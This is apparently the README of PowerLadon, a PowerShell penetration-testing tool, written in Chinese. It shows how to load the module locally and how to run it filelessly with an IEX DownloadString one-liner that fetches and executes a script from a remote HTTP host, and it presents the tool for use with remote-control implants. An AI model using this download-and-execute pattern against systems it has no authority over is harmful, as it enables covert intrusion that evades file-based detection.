### 简介
PowerLadon完美兼容win7-win10 PowerShell，无需指定.net或PowerShell版本<br>
对于不支持.net程序集的远控，可使用PowerShell版,也可远程加载实现无文件渗透<br>

#### 0x001 PowerShell本地加载<br>
```bash
> powershell 
> Import-Module .\Ladon.ps1
> Ladon OnlinePC
```
<img src=https://k8gege.github.io/k8img/Ladon/PowerLadon.gif></img>

#### 0x002 Cmd本地加载
```bash
> powershell Import-Module .\Ladon.ps1;Ladon OnlinePC
```
<img src=https://k8gege.github.io/k8img/Ladon/ps/CmdPSLadon.gif></img>

#### 0x003 Cmd远程加载
```bash
> powershell "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.5:800/Ladon.ps1'); Ladon OnlinePC"
```
<img src=https://k8gege.github.io/k8img/Ladon/ps/CmdPSRemoteLadon.gif></img>